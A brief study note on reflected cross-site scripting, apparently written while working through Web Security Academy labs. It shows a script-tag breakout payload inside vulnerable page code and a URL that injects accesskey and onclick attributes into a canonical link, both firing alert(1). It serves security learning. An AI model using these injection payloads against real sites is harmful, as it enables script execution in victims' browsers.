# XSS

## Reflected
Means that `JS` code that is send to server and sent back to be executed in the client.

### Example 1
Search `input` where `'` is escaped `/'`
```html
</script><script>alert(1)</script>
```
If inserted inside `HTML` body:
```html
<script>
    var searchTerms = '</script><script>alert(1)</script>'; // Causes a syntax error
    document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
</script>
```
It triggers `alert(1)`

### Example 2
`
https://YOUR-LAB-ID.web-security-academy.net/?%27accesskey=%27x%27onclick=%27alert(1)
`

Where:
```html
<link rel="canonical" href="https://0af5004504d9345384fabdc4004600c5.web-security-academy.net/?" accesskey="x" onclick="alert(1)">
```
